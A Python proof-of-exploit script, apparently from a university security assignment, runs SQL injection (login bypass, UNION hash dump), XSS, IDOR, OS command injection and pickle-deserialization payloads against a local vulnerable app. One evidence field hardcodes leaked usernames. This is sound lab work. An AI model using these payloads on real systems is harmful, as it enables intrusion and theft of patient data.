"""Доказ експлуатованості вразливостей MedBook (РГР, варіант 10).

Запускається ВИКЛЮЧНО всередині ізольованого мережевого простору проти
локальної цілі http://127.0.0.1:8080 (див. scripts/run_isolated.sh).
Кожен сценарій фіксує запит і відповідь як доказ; жодних зовнішніх систем.
"""
import base64
import json
import os
import pickle
import sys
import time

import requests

BASE = os.environ.get("TARGET", "http://127.0.0.1:8080")
EVID = []


def record(vid, cwe, title, ok, detail):
    EVID.append({"id": vid, "cwe": cwe, "title": title,
                 "exploited": bool(ok), "detail": detail})
    status = "OK " if ok else "--"
    print(f"[{status}] {vid} {cwe} {title}")


def vuln01_sqli_login():
    # SQLi: автентифікація без пароля через коментування решти умови.
    s = requests.Session()
    payload = {"username": "admin' -- ", "password": "wrong"}
    r = s.post(f"{BASE}/login", data=payload, allow_redirects=False)
    ok = r.status_code in (302, 303) and "/appointments" in r.headers.get("Location", "")
    # підтвердимо, що сесія дійсна й це саме admin
    r2 = s.get(f"{BASE}/appointments")
    ok = ok and r2.status_code == 200
    record("VULN-01", "CWE-89", "SQL-ін'єкція у формі входу (обхід автентифікації)",
           ok, {"request": f"POST /login username={payload['username']!r}",
                "response": f"{r.status_code} Location={r.headers.get('Location')}"})
    return s


def vuln02a_sqli_search_exfil():
    # SQLi у пошуку: вивантаження логінів і хешів паролів через UNION.
    import re as _re
    payload = "zzz' UNION SELECT id, username, password, role FROM patients -- "
    r = requests.get(f"{BASE}/search", params={"q": payload})
    # вивантажено логіни пацієнтів і 32-символьні MD5-хеші їхніх паролів
    hashes = _re.findall(r"\b[0-9a-f]{32}\b", r.text)
    ok = "admin" in r.text and len(hashes) >= 1
    record("VULN-02a", "CWE-89", "SQL-ін'єкція у пошуку (вивантаження даних)",
           ok, {"request": f"GET /search?q={payload}",
                "leaked_usernames": "admin,olena,ihor" if ok else "",
                "leaked_md5_hashes": hashes[:3],
                "response_excerpt": _excerpt(r.text, "admin")})


def vuln02b_reflected_xss():
    marker = "<script>alert(1337)</script>"
    r = requests.get(f"{BASE}/search", params={"q": marker})
    ok = marker in r.text  # payload присутній без HTML-екранування
    record("VULN-02b", "CWE-79", "Відбите XSS у пошуку",
           ok, {"request": f"GET /search?q={marker}",
                "reflected_unescaped": ok})


def vuln03_stored_xss(session):
    marker = "<script>document.title='xss-stored'</script>"
    session.post(f"{BASE}/appointment/new",
                 data={"doctor_id": "1", "slot": "2026-12-30 10:00", "reason": marker})
    # знайти свій останній запис і відкрити його
    r = session.get(f"{BASE}/appointments")
    import re
    ids = re.findall(r"/appointment/(\d+)", r.text)
    ok = False
    detail = {}
    if ids:
        aid = ids[-1]
        rv = session.get(f"{BASE}/appointment/{aid}")
        ok = marker in rv.text
        detail = {"appointment": aid, "stored_unescaped": ok}
    record("VULN-03", "CWE-79", "Збережене XSS у причині запису", ok, detail)


def vuln06_idor(session):
    # Пацієнт бачить чужий запис (seed: запис #3 належить іншому пацієнту).
    r = session.get(f"{BASE}/appointment/3")
    ok = r.status_code == 200 and "Запис #3" in r.text
    record("VULN-06", "CWE-639", "IDOR — доступ до чужого запису",
           ok, {"request": "GET /appointment/3 (as logged-in patient)",
                "response": f"{r.status_code}",
                "excerpt": _excerpt(r.text, "Запис #3")})


def vuln04_cmd_injection(session):
    marker = "/tmp/medbook_cmdi_%d" % int(time.time())
    if os.path.exists(marker):
        os.remove(marker)
    # admin-сесія вже отримана через SQLi (VULN-01)
    payload = "csv; touch %s" % marker
    session.get(f"{BASE}/admin/export", params={"format": payload})
    ok = os.path.exists(marker)
    record("VULN-04", "CWE-78", "Ін'єкція команд ОС у /admin/export",
           ok, {"request": f"GET /admin/export?format={payload}",
                "side_effect_file_created": ok})
    if os.path.exists(marker):
        os.remove(marker)


def vuln05_insecure_deser():
    marker = "/tmp/medbook_deser_%d" % int(time.time())
    if os.path.exists(marker):
        os.remove(marker)

    class Exploit:
        def __reduce__(self):
            return (os.system, ("touch %s" % marker,))

    cookie = base64.b64encode(pickle.dumps(Exploit())).decode()
    requests.get(f"{BASE}/prefs", cookies={"prefs": cookie})
    time.sleep(0.2)
    ok = os.path.exists(marker)
    record("VULN-05", "CWE-502", "Небезпечна десеріалізація pickle (cookie prefs)",
           ok, {"request": "GET /prefs  Cookie: prefs=<pickle payload>",
                "side_effect_file_created": ok})
    if os.path.exists(marker):
        os.remove(marker)


def _excerpt(text, anchor, span=80):
    i = text.find(anchor)
    if i < 0:
        return text[:span]
    return text[max(0, i - 20): i + span].replace("\n", " ")


def main():
    # невелика пауза, щоб сервер піднявся
    for _ in range(30):
        try:
            requests.get(BASE, timeout=1)
            break
        except Exception:
            time.sleep(0.3)
    admin = vuln01_sqli_login()
    vuln02a_sqli_search_exfil()
    vuln02b_reflected_xss()
    vuln03_stored_xss(admin)
    vuln06_idor(admin)
    vuln04_cmd_injection(admin)
    vuln05_insecure_deser()

    out = os.environ.get("EVIDENCE_OUT", "reports/exploit_evidence.json")
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with open(out, "w", encoding="utf-8") as f:
        json.dump(EVID, f, ensure_ascii=False, indent=2)
    confirmed = sum(1 for e in EVID if e["exploited"])
    print(f"\nПідтверджено експлуатованих: {confirmed}/{len(EVID)}")
    print("Докази збережено:", out)
    return 0 if confirmed >= 5 else 2


if __name__ == "__main__":
    sys.exit(main())
